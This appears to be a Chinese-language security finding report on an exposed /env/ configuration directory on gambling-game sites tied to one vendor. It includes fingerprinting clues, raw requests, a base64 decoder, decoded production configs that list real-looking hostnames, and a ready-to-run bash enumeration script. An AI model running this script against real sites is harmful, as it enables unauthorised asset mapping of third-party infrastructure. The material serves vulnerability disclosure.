# JDB 系静态 /env/ 配置目录未授权泄露（资产测绘级）

## 0. 指纹（为什么判断是同一供应商）

- 站点为游戏/博彩前端（Cloudflare 后，静态资源与游戏前端同域）。
- 首页 JS 内有 `gameConfig` 对象，含 `lineInfoFileName`（当前游玩线代号）。
- Web 根存在 `/env/` 目录，里面是 `loggerConfig.json` + 若干 `<envName>.json`。
- 这些 JSON **不是裸 JSON**，正文形如：

```
jewogICJkYlZlcnNpb24iOiAxMCwKICAiY29sbGVjdE9uRGVtYW5kIjogZmFsc2Us...
 ^
 首字符固定 'j'，其后是 base64(JSON)，且 len(body) % 4 == 1
```

识别三连：`200 + application/json` / 首字符 `j` / 长度 mod 4 == 1。

---

## 1. 拉 loggerConfig.json（拿环境名字典）

```
GET /env/loggerConfig.json HTTP/1.1
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```

实测回显：

```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 2601
```

解码脚本（**必须去掉首字符 + 补 padding**）：

```python
import base64, json
t = open('loggerConfig.txt', 'rb').read().decode().strip()
obj = json.loads(base64.b64decode(t[1:] + '=' * (-len(t[1:]) % 4)))
print(json.dumps(obj, indent=1, ensure_ascii=False))
```

解码后结构（本环境实例，环境名清单即后续字典）：

```json
{
 "dbVersion": 10,
 "tick": 1500,
 "realtimeCollect": [
   "rd","qa","api_demo","api_demo_2",
   "jdb168","jdb247","ext1688",
   "gcp168","gcp247","gcp247soam","gcp1688",
   "gtf_rd","gtf_qa","gtf_test","gtf_test_2","gtf_t16","gtf_b7",
   "gtf_ext","gtf_g16","gtf_g7","gtf_g7soam","gtf_gxt",
   "jdb17","yskj888"
 ],
 "logger": { "<envName>": "https://collectordev.<vendor-domain>/api/logs" }
}
```

要点：
- `realtimeCollect` = 该部署的**全部环境命名空间**，直接作为下一步 `/env/<name>.json` 的字典。
- `logger` 全指向同一个日志采集端（dev 采集域名）。命名规律可读：`api_demo*` = 演示线，`gcp*`/`jdb*`/`ext*`/`gtf_*` = 各运营线，`*soam` = 疑似 SOA/管理线。

---

## 2. 按名字枚举 /env/<name>.json

```
GET /env/gcp1688.json HTTP/1.1
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0
Accept: */*
```

实测：`200 / Content-Length: 1493`，解码后（真实生产环境配置，域名字面按实测保留，复用时只需看结构）：

```json
{
 "web":  { "domains": ["eweb03.js-mingyi.com","eweb09.js-mingyi.com","eweb10.js-mingyi.com","eweb12.js-mingyi.com"] },
 "agent":{ "domains": ["eag10.jdb1688.net","eag12.jdb1688.net"] },
 "st":   { "domains": ["est03.js-mingyi.com_443_0","est09...","est10...","est12..."] },
 "ba":   { "domains": ["eba03.js-mingyi.com_443_0","eba09...","eba10...","eba12..."] },
 "envObj": {
   "lineInfoFileName": "gcp1688",
   "report": "https://eplayer1688.jdb199.com",
   "gameapp": "https://jvika.m8jvydr5.com/",
   "home": "wgh.m8jvydr5.com",
   "jobServer": "https://eventapi.jdb188.net",
   "speedyBaseMark": "4",
   "achievementUI": "https://eachvuiext.lhj787.com/"
 },
 "gameAppByCurrency": { "RP": "https://jvika.m8jvydr5.com/", "RPO": "https://jvika.m8jvydr5.com/" },
 "homeUrlByCurrency": { "RP": "wgh.m8jvydr5.com", "RPO": "wgh.m8jvydr5.com" }
}
```

字段语义（复用时的读取顺序）：
| 字段 | 含义 |
|---|---|
| `envObj.jobServer` | 事件/任务 API 主机 —— **判 demo vs 生产的第一依据** |
| `envObj.report` | 玩家中心 / 报表主机 |
| `envObj.gameapp` / `home` | 游戏入口 / 首页 |
| `envObj.achievementUI` | 成就前端 |
| `agent.domains` | 代理（agent）API 主机 |
| `web/st/ba.domains` | 群聊 / 统计 / 后台 类前端域（`_443_0` 后缀是「域名_端口_序号」拼装格式） |
| `gameAppByCurrency` / `homeUrlByCurrency` | 按货币（RP/RPO…）的入口映射 |

---

## 3. demo / 生产 对照（关键判据）

同目录下 `api_demo_2.json`：`200 / 1461B`

```json
{
 "web":  { "domains": ["web01..web05.jygrq.com"] },
 "agent":{ "domains": ["ag01..ag03.jygrq.com"] },
 "st":   { "domains": ["st01..st05.jygrq.com_443_0"] },
 "ba":   { "domains": ["ba01..ba05.jygrq.com_443_0"] },
 "envObj": {
   "lineInfoFileName": "api_demo_2",
   "report": "https://player.jygrq.com",
   "jobServer": "https://eventapidemo2.jdb188.net",
   "memberSysUI": "https://memapidemo2.mxeomber.com"
 }
}
```

- `api_demo_2` 的 `jobServer` = `eventapidemo2.*`（带 demo）→ 演示线
- `gcp1688` 的 `jobServer` = `eventapi.*`（不带 demo）→ **生产线**
- 站点首页 `gameConfig.lineInfoFileName` = `api_demo_2`，与同目录 demo 配置对齐 → 坐实当前游玩的是 demo，而 `gcp1688` 是同供应商真实生产拓扑。

---

## 4. 阴性对照（必做，避免 catch-all 误报）

```
/env/                                   -> 404 Not Found
/env/zz-no-such-file-<random>.json      -> 404 / 27150B / sha 62c1c0b2...
/env/api.json  api_1.json  api_2.json  api_demo.json  api_prod.json
/env/config.json  config.js  prod.json  secret.json  index.json  env.json   -> 全部同名同体 404
loggerConfig 中其余 21 个环境名（jdb168/jdb247/ext1688/gcp168/gcp247/gtf_* …）-> 全部 404
```

结论：该主机只落地了 `api_demo_2` 与 `gcp1688` 两份真实配置；404 页统一 27150B 且与随机路径逐字节同体（sha 一致），因此所有「200」都是真文件、所有「404」都不是业务兜底。

范围边界（同一批子域测试）：
- `m.` / `static.` / `pp.<...>` 上 `/env/loggerConfig.json` 全 404 同体 → 该目录未复制到这些主机。
- `api_<...>` 主机返回 Cloudflare 530（origin DNS error）→ 不适用。

---

## 5. 影响与上限

- 匿名者可零凭据取得：供应商 24 个环境名 + 日志采集端、以及**真实生产环境**的事件 API / 玩家报表 / 代理 API / 游戏与成就前端 / 按货币入口映射。
- 价值在于**同供应商其它运营线的定向资产测绘**（拿到生产 jobServer / report / agent 主机后才能规划后续，不能直接登录）。
- 配置中**无** operator / DealerNum / 账号口令 / 密钥 → 未取得后台或服务器权限，不构成 RCE 或资金级突破。
- 合规：拿到域外生产主机仅作记录，不向其发包；后续验证须另行确认授权范围。

---

## 6. 一键复现脚本（把 TARGET 换成站点）

```bash
TARGET='https://<TARGET_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 阴性基线
curl -sk --noproxy '*' -o /dev/null -w 'baseline404 %{http_code} %{size_download}\n' \
  "$TARGET/env/zz-nope-$RANDOM.json"

# 1) loggerConfig
curl -sk --noproxy '*' -A "$UA" -o loggerConfig.txt -w 'loggerConfig %{http_code} %{size_download}\n' \
  "$TARGET/env/loggerConfig.json"

# 2) 解码取名字
python - <<'PY'
import base64, json
t = open('loggerConfig.txt','rb').read().decode().strip()
o = json.loads(base64.b64decode(t[1:] + '='*(-len(t[1:])%4)))
open('env_enum.json','w').write(json.dumps(o, indent=1, ensure_ascii=False))
print(o['realtimeCollect'])
PY

# 3) 逐个枚举（串行，间隔 2s）
for n in $(python -c "import json;print('\n'.join(json.load(open('env_enum.json'))['realtimeCollect']))"); do
  printf '%-14s ' "$n"
  curl -sk --noproxy '*' -o "env_$n.json" -w '%{http_code} %{size_download}\n' "$TARGET/env/$n.json"
  sleep 2
done

# 4) 解码命中的配置
python - <<'PY'
import base64, json, glob
for f in glob.glob('env_*.json'):
    t = open(f,'rb').read().decode('utf-8','ignore').strip()
    if not t.startswith('j') or len(t) % 4 != 1:
        continue
    try:
        o = json.loads(base64.b64decode(t[1:] + '='*(-len(t[1:])%4)))
    except Exception:
        continue
    print('==', f, '==')
    print(json.dumps(o.get('envObj', o), indent=1, ensure_ascii=False)[:1200])
PY
```